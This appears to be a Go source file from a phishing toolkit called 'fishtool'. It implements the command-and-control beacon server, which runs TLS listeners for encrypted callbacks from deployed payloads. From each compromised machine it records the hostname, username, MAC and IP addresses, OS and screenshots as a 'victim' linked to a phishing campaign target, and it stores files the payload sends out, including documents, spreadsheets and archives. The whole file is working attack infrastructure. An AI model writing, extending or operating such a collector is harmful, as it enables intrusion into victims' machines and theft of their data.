package beacon

import (
	"context"
	"crypto/rsa"
	"crypto/tls"
	"encoding/binary"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"fishtool/internal/api/shared"
	"fishtool/internal/attachmentfile"
	"fishtool/internal/crypto"
	"fishtool/internal/doctime"
	domainbeacon "fishtool/internal/domain/beacon"
	domaintracking "fishtool/internal/domain/tracking"
	"fishtool/internal/dropevent"
	"fishtool/internal/guard"
	"fishtool/internal/logutil"
	eventssvc "fishtool/internal/service/events"
	"fishtool/internal/store"
)

type Store interface {
	store.BeaconStore
	store.BuildAuditStore
	WriteCampaignEvent(ctx context.Context, e store.CampaignEvent) error
	WriteDropEvent(ctx context.Context, e store.DropEvent) error
	GetTarget(ctx context.Context, campaignID, targetID string) (store.CampaignTarget, error)
}

type refLock struct {
	mu   sync.Mutex
	refs int
}

type Service struct {
	store           Store
	mu              sync.RWMutex
	closed          bool
	opMu            sync.Mutex
	opLocks         map[string]*refLock
	listeners       map[string]*managedListener
	evidenceDir     string
	connectionSlots chan struct{}
	fileUploadSlots chan struct{}
	graceWaiters    chan struct{}
	replayMu        sync.Mutex
	replay          map[string]*payloadReplayState
	privKey         atomic.Pointer[rsa.PrivateKey]
	tlsCert         atomic.Pointer[tls.Certificate]
	guard           atomic.Pointer[guard.Guard]
	drops           *dropevent.Recorder
	broker          *eventssvc.Broker
}

const (
	maxBeaconConnections   = 64
	maxFileUploadSlots     = 8
	maxReplayPayloads      = 4096
	maxRetiredSessions     = 64
	maxOutOfOrderSeqDelta  = 32
	maxGraceWaiters        = 32
	maxConnsPerIP          = 32
	maxBeaconPayloadBytes  = 64 << 10
	maxBeaconFileBytes     = 20 << 20
	evidenceReferenceGrace = 3 * time.Second
)

func frameSizeLimit(typ byte) int {
	if typ == CallbackTypeFile {
		return maxBeaconFileBytes
	}
	return maxBeaconPayloadBytes
}

type managedListener struct {
	listener net.Listener
	config   store.BeaconListener
	cancel   context.CancelFunc
	server   *http.Server
}

type payloadReplayState struct {
	activeSession string
	maxSeq        int64
	seenSeqs      map[int64]struct{}
	retiredOrder  []string
	retiredSet    map[string]struct{}
}

func (s *Service) claimReplayState(ctx context.Context, payloadID string, session []byte, seq int64) bool {
	if seq <= 0 {
		return false
	}
	sessKey := string(session)

	s.replayMu.Lock()
	if s.replay == nil {
		s.replay = make(map[string]*payloadReplayState)
	}
	if st, ok := s.replay[payloadID]; ok {
		if _, retired := st.retiredSet[sessKey]; retired {
			s.replayMu.Unlock()
			return false
		}
		if st.activeSession == sessKey {
			if _, dup := st.seenSeqs[seq]; dup {
				s.replayMu.Unlock()
				return false
			}
			if seq < st.maxSeq {
				if st.maxSeq-seq > maxOutOfOrderSeqDelta {
					s.replayMu.Unlock()
					return false
				}
				st.seenSeqs[seq] = struct{}{}
				s.replayMu.Unlock()
				return true
			}
		}
	}
	s.replayMu.Unlock()

	if fresh, err := s.store.ClaimPayloadSequence(ctx, payloadID, session, seq); err != nil || !fresh {
		return false
	}

	s.replayMu.Lock()
	defer s.replayMu.Unlock()
	if s.replay == nil {
		s.replay = make(map[string]*payloadReplayState)
	}
	st, ok := s.replay[payloadID]
	if !ok {
		if len(s.replay) >= maxReplayPayloads {
			for k := range s.replay {
				delete(s.replay, k)
				break
			}
		}
		s.replay[payloadID] = &payloadReplayState{
			activeSession: sessKey, maxSeq: seq,
			seenSeqs:   map[int64]struct{}{seq: {}},
			retiredSet: make(map[string]struct{}),
		}
		return true
	}
	if st.activeSession != sessKey {
		if st.activeSession != "" {
			if _, exists := st.retiredSet[st.activeSession]; !exists {
				if len(st.retiredOrder) >= maxRetiredSessions {
					delete(st.retiredSet, st.retiredOrder[0])
					st.retiredOrder = st.retiredOrder[1:]
				}
				st.retiredOrder = append(st.retiredOrder, st.activeSession)
				st.retiredSet[st.activeSession] = struct{}{}
			}
		}
		st.activeSession, st.maxSeq, st.seenSeqs = sessKey, seq, map[int64]struct{}{seq: {}}
		return true
	}
	if seq > st.maxSeq {
		st.maxSeq = seq
	}
	st.seenSeqs[seq] = struct{}{}
	if len(st.seenSeqs) > maxOutOfOrderSeqDelta*2 {
		cutoff := st.maxSeq - maxOutOfOrderSeqDelta
		for seen := range st.seenSeqs {
			if seen < cutoff {
				delete(st.seenSeqs, seen)
			}
		}
	}
	return true
}

func New(st Store, evidenceDir string) *Service {
	return &Service{
		store:           st,
		listeners:       make(map[string]*managedListener),
		evidenceDir:     evidenceDir,
		connectionSlots: make(chan struct{}, maxBeaconConnections),
		fileUploadSlots: make(chan struct{}, maxFileUploadSlots),
		graceWaiters:    make(chan struct{}, maxGraceWaiters),
		replay:          make(map[string]*payloadReplayState),
		drops:           dropevent.New(st),
	}
}

func (s *Service) SetDecryptionKey(priv *rsa.PrivateKey)  { s.privKey.Store(priv) }
func (s *Service) SetTLSCertificate(cert tls.Certificate) { s.tlsCert.Store(&cert) }
func (s *Service) SetGuard(g *guard.Guard)                { s.guard.Store(g) }
func (s *Service) SetBroker(b *eventssvc.Broker)          { s.broker = b }

func (s *Service) publishBeacon(typ, campaignID string) {
	if s.broker != nil {
		s.broker.Publish(eventssvc.Event{Topic: eventssvc.TopicBeacon, Type: typ, CampaignID: campaignID})
	}
}

func (s *Service) targetEmailBlocked(ctx context.Context, audit store.BuildAudit) bool {
	g := s.guard.Load()
	if g == nil {
		return false
	}
	blocked, _ := s.drops.EmailBlocked(ctx, g.EmailBlocked, audit.CampaignID, audit.TargetID, "c2", "邮箱在黑名单中，回连未入库")
	return blocked
}

func (s *Service) SetEvidenceDir(dir string) {
	if s == nil {
		return
	}
	s.mu.Lock()
	s.evidenceDir = dir
	s.mu.Unlock()
}

func (s *Service) evidenceDirPath() string {
	s.mu.RLock()
	defer s.mu.RUnlock()
	return s.evidenceDir
}

func (s *Service) lockListenerOp(id string) func() {
	s.opMu.Lock()
	if s.opLocks == nil {
		s.opLocks = make(map[string]*refLock)
	}
	rl, ok := s.opLocks[id]
	if !ok {
		rl = &refLock{}
		s.opLocks[id] = rl
	}
	rl.refs++
	s.opMu.Unlock()
	rl.mu.Lock()
	return func() {
		rl.mu.Unlock()
		s.opMu.Lock()
		rl.refs--
		if rl.refs == 0 && s.opLocks[id] == rl {
			delete(s.opLocks, id)
		}
		s.opMu.Unlock()
	}
}

func (s *Service) StartListener(ctx context.Context, id string) error {
	unlock := s.lockListenerOp(id)
	defer unlock()
	s.mu.RLock()
	closed := s.closed
	_, running := s.listeners[id]
	s.mu.RUnlock()
	if closed {
		return errors.New("beacon service is closed")
	}
	if running {
		return nil
	}

	cfg, err := s.store.GetListener(ctx, id)
	if err != nil {
		return fmt.Errorf("get listener config: %w", err)
	}
	addr := net.JoinHostPort(cfg.BindAddr, strconv.Itoa(cfg.Port))
	rawLn, err := net.Listen("tcp", addr)
	if err != nil {
		return fmt.Errorf("listen %s: %w", addr, err)
	}

	cert := s.tlsCert.Load()
	if cert == nil {
		eph, err := crypto.NewEphemeralBeaconTLSCert()
		if err != nil {
			_ = rawLn.Close()
			return fmt.Errorf("generate TLS cert: %w", err)
		}
		cert = &eph
	}
	ln := tls.NewListener(newPerIPListener(rawLn, maxConnsPerIP), &tls.Config{
		Certificates: []tls.Certificate{*cert},
		MinVersion:   tls.VersionTLS12,
	})

	listenCtx, cancel := context.WithCancel(context.Background())
	srv := &http.Server{
		Handler:           s.beaconHTTPHandler(cfg),
		MaxHeaderBytes:    8 << 10,
		ReadHeaderTimeout: 15 * time.Second,
		ReadTimeout:       120 * time.Second,
		WriteTimeout:      30 * time.Second,
		IdleTimeout:       75 * time.Second,
		BaseContext:       func(net.Listener) context.Context { return listenCtx },
	}
	ml := &managedListener{listener: rawLn, config: cfg, cancel: cancel, server: srv}

	s.mu.Lock()
	if s.closed {
		s.mu.Unlock()
		_ = rawLn.Close()
		cancel()
		return errors.New("beacon service is closed")
	}
	if _, ok := s.listeners[id]; ok {
		s.mu.Unlock()
		_ = rawLn.Close()
		cancel()
		return nil
	}
	s.listeners[id] = ml
	s.mu.Unlock()

	if err := s.store.SetListenerStatus(ctx, id, string(domainbeacon.ListenerRunning)); err != nil {
		_ = rawLn.Close()
		cancel()
		s.mu.Lock()
		if s.listeners[id] == ml {
			delete(s.listeners, id)
		}
		s.mu.Unlock()
		return fmt.Errorf("set listener status: %w", err)
	}
	s.publishBeacon(eventssvc.TypeBeaconListener, "")
	go s.serveListener(id, ml, ln)
	return nil
}

func (s *Service) serveListener(id string, ml *managedListener, ln net.Listener) {
	err := ml.server.Serve(ln)
	s.mu.Lock()
	if s.listeners[id] != ml {
		s.mu.Unlock()
		return
	}
	delete(s.listeners, id)
	s.mu.Unlock()

	if err == nil || errors.Is(err, http.ErrServerClosed) {
		return
	}
	logutil.Errorf("beacon listener %s stopped serving: %v", id, err)
	writeCtx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	if serr := s.store.SetListenerStatus(writeCtx, id, string(domainbeacon.ListenerStopped)); serr != nil {
		logutil.Errorf("beacon listener %s: record stop after a serve failure: %v", id, serr)
	}
	s.publishBeacon(eventssvc.TypeBeaconListener, "")
}

func (s *Service) StopListener(ctx context.Context, id string) error {
	unlock := s.lockListenerOp(id)
	defer unlock()
	s.mu.Lock()
	ml, ok := s.listeners[id]
	if ok {
		delete(s.listeners, id)
	}
	s.mu.Unlock()

	if ok {
		shutdownCtx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
		defer cancel()
		if err := ml.server.Shutdown(shutdownCtx); err != nil {
			_ = ml.server.Close()
		}
		ml.cancel()
	}
	err := s.store.SetListenerStatus(ctx, id, string(domainbeacon.ListenerStopped))
	if err == nil {
		s.publishBeacon(eventssvc.TypeBeaconListener, "")
	}
	return err
}

func (s *Service) IsRunning(id string) bool {
	s.mu.RLock()
	defer s.mu.RUnlock()
	_, ok := s.listeners[id]
	return ok
}

func (s *Service) RunningCount() int {
	if s == nil {
		return 0
	}
	s.mu.RLock()
	defer s.mu.RUnlock()
	return len(s.listeners)
}

func (s *Service) RestoreRunningListeners(ctx context.Context) error {
	listeners, err := s.store.ListRunningListeners(ctx)
	if err != nil {
		return fmt.Errorf("list running listeners: %w", err)
	}
	for _, l := range listeners {
		if err := s.StartListener(ctx, l.ID); err != nil {
			if statusErr := s.store.SetListenerStatus(ctx, l.ID, string(domainbeacon.ListenerStopped)); statusErr != nil {
				logutil.Errorf("beacon: restore listener %s: mark stopped: %v", l.ID, statusErr)
			}
			logutil.Errorf("beacon: restore listener %s (%s:%d) failed, marked stopped: %v", l.ID, l.BindAddr, l.Port, err)
			continue
		}
		logutil.Infof("beacon: restored listener %s (%s:%d)", l.ID, l.BindAddr, l.Port)
	}
	return nil
}

func (s *Service) Close() {
	s.mu.Lock()
	s.closed = true
	listeners := s.listeners
	s.listeners = make(map[string]*managedListener)
	s.mu.Unlock()

	shutdownCtx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	var wg sync.WaitGroup
	for _, ml := range listeners {
		wg.Add(1)
		go func(m *managedListener) {
			defer wg.Done()
			if err := m.server.Shutdown(shutdownCtx); err != nil {
				_ = m.server.Close()
			}
			m.cancel()
		}(ml)
	}
	wg.Wait()
}

type beaconPayload struct {
	Hostname        string `json:"主机名"`
	Username        string `json:"用户名"`
	MACAddress      string `json:"MAC地址"`
	InternalIPs     string `json:"内网IP"`
	PublicIP        string `json:"公网IP"`
	OSVersion       string `json:"系统版本"`
	Uptime          string `json:"运行时间"`
	ScreenshotLocal string `json:"截图路径"`
	ScreenshotFile  string `json:"截图文件"`
	PayloadID       string `json:"载荷ID"`
}

var (
	knownBeaconKeys = map[string]bool{
		"主机名": true, "用户名": true, "MAC地址": true, "内网IP": true,
		"公网IP": true, "系统版本": true, "运行时间": true, "截图路径": true,
		"截图文件": true, "载荷ID": true, "目标标签": true,
	}
	allowedEvidenceCategories = map[string]struct{}{"截图": {}, "evidence": {}, "letters": {}}
	allowedEvidenceExtensions = map[string]struct{}{
		".jpg": {}, ".jpeg": {}, ".png": {}, ".gif": {}, ".bmp": {}, ".webp": {},
		".pdf": {}, ".txt": {}, ".csv": {}, ".log": {},
		".doc": {}, ".docx": {}, ".xls": {}, ".xlsx": {}, ".ppt": {}, ".pptx": {},
		".zip": {}, ".7z": {}, ".gz": {}, ".mp4": {},
	}
)

func extractExtraJSON(raw []byte) string {
	var all map[string]any
	if json.Unmarshal(raw, &all) != nil {
		return ""
	}
	for k := range knownBeaconKeys {
		delete(all, k)
	}
	if len(all) == 0 {
		return ""
	}
	compact, err := json.Marshal(all)
	if err != nil {
		return ""
	}
	return string(compact)
}

func (s *Service) beaconHTTPHandler(cfg store.BeaconListener) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if !s.guard.Load().AllowC2IP(shared.ClientIPKey(r)) {
			w.WriteHeader(http.StatusNoContent)
			return
		}
		select {
		case s.connectionSlots <- struct{}{}:
			var released bool
			releaseSlot := func() {
				if !released {
					released = true
					<-s.connectionSlots
				}
			}
			defer releaseSlot()
			prefix := make([]byte, callbackHeaderLen+callbackEnvelopeLen)
			if _, err := io.ReadFull(r.Body, prefix); err != nil {
				return
			}
			headerPayloadID, typ, ok := ParseCallbackHeader(prefix[:callbackHeaderLen])
			if !ok {
				return
			}
			// Reject unknown or unauthorized payload IDs BEFORE allocating large buffers or holding file upload slots.
			headerAudit, authOK := s.authorizePayload(r.Context(), headerPayloadID)
			if !authOK {
				w.WriteHeader(http.StatusNoContent)
				return
			}
			limit := frameSizeLimit(typ)
			lenOff := callbackHeaderLen + callbackKeyWrapLen + callbackNonceLen
			bodyLen := binary.BigEndian.Uint32(prefix[lenOff : lenOff+callbackLenFieldLen])
			if uint64(bodyLen) < prefixLen || uint64(bodyLen) > uint64(limit) {
				return
			}
			if typ == CallbackTypeFile && s.fileUploadSlots != nil {
				select {
				case s.fileUploadSlots <- struct{}{}:
					defer func() { <-s.fileUploadSlots }()
				default:
					http.Error(w, "busy", http.StatusServiceUnavailable)
					return
				}
			}
			wantRest := int64(bodyLen) + 16
			r.Body = http.MaxBytesReader(w, r.Body, wantRest+64<<10)
			// Read incrementally instead of upfront 20 MiB allocation to prevent slow-trickle RAM DoS.
			rest, err := io.ReadAll(io.LimitReader(r.Body, wantRest+1))
			if err != nil || int64(len(rest)) != wantRest {
				http.Error(w, "bad request", http.StatusBadRequest)
				return
			}
			data := make([]byte, len(prefix)+len(rest))
			copy(data, prefix)
			copy(data[len(prefix):], rest)
			sourceIP := r.RemoteAddr
			if host, _, err := net.SplitHostPort(sourceIP); err == nil {
				sourceIP = host
			}
			s.processFrame(context.WithoutCancel(r.Context()), cfg, data, sourceIP, headerAudit, releaseSlot)
			w.WriteHeader(http.StatusNoContent)
		default:
			http.Error(w, "busy", http.StatusServiceUnavailable)
		}
	})
}

func (s *Service) authorizePayload(ctx context.Context, payloadID string) (store.BuildAudit, bool) {
	if payloadID == "" {
		return store.BuildAudit{}, false
	}
	audit, err := s.store.GetBuildAuditByPayloadID(ctx, payloadID)
	if err != nil || audit.PayloadID != payloadID {
		logutil.Warnf("beacon: rejected unknown payload credential")
		return store.BuildAudit{}, false
	}
	if !s.guard.Load().AllowC2Payload(payloadID) || s.targetEmailBlocked(ctx, audit) {
		return store.BuildAudit{}, false
	}
	return audit, true
}

func (s *Service) processFrame(ctx context.Context, cfg store.BeaconListener, data []byte, sourceIP string, preAuth store.BuildAudit, releaseSlot func()) {
	if len(data) < callbackHeaderLen {
		return
	}
	headerPID, typ, ok := ParseCallbackHeader(data[:callbackHeaderLen])
	if !ok {
		return
	}
	limit := frameSizeLimit(typ)
	if len(data) > callbackHeaderLen+callbackEnvelopeLen+limit+16 {
		return
	}
	plaintext, err := DecryptFrameBody(data[callbackHeaderLen:], s.privKey.Load())
	if err != nil {
		return
	}
	session, seq, plaintext, pok := SplitSessionPrefix(plaintext)
	if !pok {
		return
	}

	switch typ {
	case CallbackTypeJSON:
		var payload beaconPayload
		if json.Unmarshal(plaintext, &payload) != nil {
			return
		}
		if payload.PayloadID == "" {
			return
		}
		if headerPID != "" && headerPID != payload.PayloadID {
			logutil.Warnf("beacon: rejected frame with mismatched header/body payload_id")
			return
		}
		audit := preAuth
		if audit.PayloadID != payload.PayloadID {
			var authOK bool
			audit, authOK = s.authorizePayload(ctx, payload.PayloadID)
			if !authOK {
				return
			}
		}
		if !s.claimReplayState(ctx, payload.PayloadID, session, seq) {
			logutil.Warnf("beacon: dropped replayed frame (sequence did not advance)")
			return
		}
		s.handleJSONCallback(ctx, cfg, payload, audit, plaintext, sourceIP, releaseSlot)
	case CallbackTypeFile:
		meta, fileBytes, ok := parseEvidenceMeta(plaintext)
		if !ok {
			return
		}
		if meta.PayloadID == "" {
			return
		}
		if headerPID != "" && headerPID != meta.PayloadID {
			logutil.Warnf("beacon: rejected file frame with mismatched header/body payload_id")
			return
		}
		if preAuth.PayloadID != meta.PayloadID {
			if _, ok := s.authorizePayload(ctx, meta.PayloadID); !ok {
				return
			}
		}
		if !s.claimReplayState(ctx, meta.PayloadID, session, seq) {
			logutil.Warnf("beacon: dropped replayed file frame (sequence did not advance)")
			return
		}
		s.storeEvidenceFile(meta.PayloadID, meta, fileBytes)
	}
}

func (s *Service) handleJSONCallback(ctx context.Context, cfg store.BeaconListener, payload beaconPayload, audit store.BuildAudit, plaintext []byte, sourceIP string, releaseSlot func()) {
	if payload.PublicIP == "" {
		payload.PublicIP = sourceIP
	}
	defaultUnknown := func(s *string) {
		if *s == "" {
			*s = "Unknown"
		}
	}
	defaultUnknown(&payload.Hostname)
	defaultUnknown(&payload.Username)
	defaultUnknown(&payload.OSVersion)

	screenshotFile, _ := attachmentfile.SafeStorageName(payload.ScreenshotFile)
	if screenshotFile != "" {
		path := filepath.Join(s.evidenceDirPath(), "截图", payload.PayloadID, screenshotFile)
		if _, err := os.Stat(path); err != nil {
			if releaseSlot != nil {
				releaseSlot()
			}
			s.waitForEvidenceFile(path)
		}
		if _, err := os.Stat(path); err != nil {
			screenshotFile = ""
		}
	}

	now := doctime.Now()
	created, err := s.store.CreateVictim(ctx, store.BeaconVictim{
		ListenerID: cfg.ID, PayloadID: payload.PayloadID,
		CampaignID: audit.CampaignID, TargetID: audit.TargetID,
		Hostname: payload.Hostname, Username: payload.Username,
		MACAddress: payload.MACAddress, InternalIPs: payload.InternalIPs,
		PublicIP: payload.PublicIP, OSVersion: payload.OSVersion, Uptime: payload.Uptime,
		ScreenshotFile: screenshotFile, ScreenshotLocal: payload.ScreenshotLocal,
		SocketSourceIP: sourceIP, ExtraJSON: extractExtraJSON(plaintext),
		FirstSeenAt: now, LastSeenAt: now,
	})
	if err != nil {
		logutil.Warnf("beacon: create victim: %v", err)
		return
	}
	s.publishBeacon(eventssvc.TypeBeaconCheckin, audit.CampaignID)

	if audit.CampaignID != "" && audit.TargetID != "" {
		meta, _ := json.Marshal(map[string]string{
			"victim_id": created.ID, "payload_id": payload.PayloadID,
			"hostname": payload.Hostname, "username": payload.Username, "os_version": payload.OSVersion,
		})
		if err := s.store.WriteCampaignEvent(ctx, store.CampaignEvent{
			CampaignID: audit.CampaignID, TargetID: audit.TargetID,
			EventType: string(domaintracking.EventPayloadExecuted), IP: sourceIP, MetadataJSON: string(meta),
		}); err != nil {
			logutil.Errorf("beacon: write payload_executed event campaign=%s target=%s: %v", audit.CampaignID, audit.TargetID, err)
		}
	}
}

func (s *Service) waitForEvidenceFile(path string) {
	select {
	case s.graceWaiters <- struct{}{}:
		defer func() { <-s.graceWaiters }()
		for deadline := time.Now().Add(evidenceReferenceGrace); time.Now().Before(deadline); {
			time.Sleep(50 * time.Millisecond)
			if _, err := os.Stat(path); err == nil {
				return
			}
		}
	default:
	}
}

type evidenceMeta struct {
	PayloadID string `json:"载荷ID"`
	Name      string `json:"name"`
	Category  string `json:"category"`
}

func parseEvidenceMeta(plaintext []byte) (evidenceMeta, []byte, bool) {
	var meta evidenceMeta
	if len(plaintext) < 2 {
		return meta, nil, false
	}
	metaLen := int(plaintext[0])<<8 | int(plaintext[1])
	if metaLen > len(plaintext)-2 || metaLen > 4096 || json.Unmarshal(plaintext[2:2+metaLen], &meta) != nil {
		return meta, nil, false
	}
	return meta, plaintext[2+metaLen:], true
}

func (s *Service) storeEvidenceFile(payloadID string, meta evidenceMeta, fileBytes []byte) {
	if strings.TrimSpace(s.evidenceDirPath()) == "" {
		return
	}
	if _, ok := allowedEvidenceCategories[meta.Category]; !ok {
		return
	}
	safeName, err := attachmentfile.SafeStorageName(meta.Name)
	if _, extOK := allowedEvidenceExtensions[strings.ToLower(filepath.Ext(safeName))]; err != nil || safeName == "" || !extOK {
		return
	}
	dir := filepath.Join(s.evidenceDirPath(), meta.Category, payloadID)
	if os.MkdirAll(dir, 0o700) != nil {
		return
	}
	path := filepath.Join(dir, safeName)
	f, err := os.OpenFile(path, os.O_WRONLY|os.O_CREATE|os.O_EXCL, 0o600)
	if err != nil {
		return
	}
	_, werr := f.Write(fileBytes)
	if cerr := f.Close(); werr != nil || cerr != nil {
		_ = os.Remove(path)
		return
	}
	s.pruneEvidence(meta.Category, payloadID)
}

func (s *Service) pruneEvidence(category, payloadID string) {
	const (
		maxFiles  = 100
		keepFiles = 80
		grace     = 10 * time.Minute
	)
	dir := filepath.Join(s.evidenceDirPath(), category, payloadID)
	entries, err := os.ReadDir(dir)
	if err != nil || len(entries) <= maxFiles {
		return
	}
	protected, err := s.store.ListReferencedScreenshotFiles(context.Background())
	if err != nil {
		return
	}
	now := time.Now()
	type evFile struct {
		name string
		mod  time.Time
	}
	files := make([]evFile, 0, len(entries))
	for _, e := range entries {
		if e.IsDir() {
			continue
		}
		if info, err := e.Info(); err == nil {
			files = append(files, evFile{e.Name(), info.ModTime()})
		}
	}
	sort.Slice(files, func(i, j int) bool { return files[i].mod.Before(files[j].mod) })
	for remaining, i := len(files), 0; i < len(files) && remaining > keepFiles; i++ {
		f := files[i]
		if _, ok := protected[f.name]; ok || now.Sub(f.mod) < grace {
			continue
		}
		if os.Remove(filepath.Join(dir, f.name)) == nil {
			remaining--
		}
	}
}

func ValidPayloadID(id string) bool { return validPayloadID(id) }

func validPayloadID(id string) bool {
	if len(id) != 32 {
		return false
	}
	allZero := true
	for _, r := range id {
		if !((r >= '0' && r <= '9') || (r >= 'a' && r <= 'f') || (r >= 'A' && r <= 'F')) {
			return false
		}
		if r != '0' {
			allZero = false
		}
	}
	return !allZero
}

func peekFramePayloadID(typ byte, plaintext []byte) (string, bool) {
	switch typ {
	case CallbackTypeJSON:
		var probe struct {
			PayloadID string `json:"载荷ID"`
		}
		if json.Unmarshal(plaintext, &probe) != nil {
			return "", false
		}
		return probe.PayloadID, probe.PayloadID != ""
	case CallbackTypeFile:
		meta, _, ok := parseEvidenceMeta(plaintext)
		return meta.PayloadID, ok && meta.PayloadID != ""
	default:
		return "", false
	}
}

type perIPListener struct {
	net.Listener
	mu     sync.Mutex
	counts map[string]int
	cap    int
}

func newPerIPListener(ln net.Listener, cap int) *perIPListener {
	return &perIPListener{Listener: ln, counts: make(map[string]int), cap: cap}
}

func (l *perIPListener) Accept() (net.Conn, error) {
	for {
		conn, err := l.Listener.Accept()
		if err != nil {
			return nil, err
		}
		ip := remoteIP(conn)
		l.mu.Lock()
		if l.counts[ip] >= l.cap {
			l.mu.Unlock()
			_ = conn.Close()
			continue
		}
		l.counts[ip]++
		l.mu.Unlock()
		return &countingConn{Conn: conn, listener: l, ip: ip}, nil
	}
}

func (l *perIPListener) release(ip string) {
	l.mu.Lock()
	if l.counts[ip]--; l.counts[ip] <= 0 {
		delete(l.counts, ip)
	}
	l.mu.Unlock()
}

type countingConn struct {
	net.Conn
	once     sync.Once
	listener *perIPListener
	ip       string
}

func (c *countingConn) Close() error {
	c.once.Do(func() { c.listener.release(c.ip) })
	return c.Conn.Close()
}

func remoteIP(conn net.Conn) string {
	if addr, ok := conn.RemoteAddr().(*net.TCPAddr); ok {
		return addr.IP.String()
	}
	if host, _, err := net.SplitHostPort(conn.RemoteAddr().String()); err == nil {
		return host
	}
	return conn.RemoteAddr().String()
}
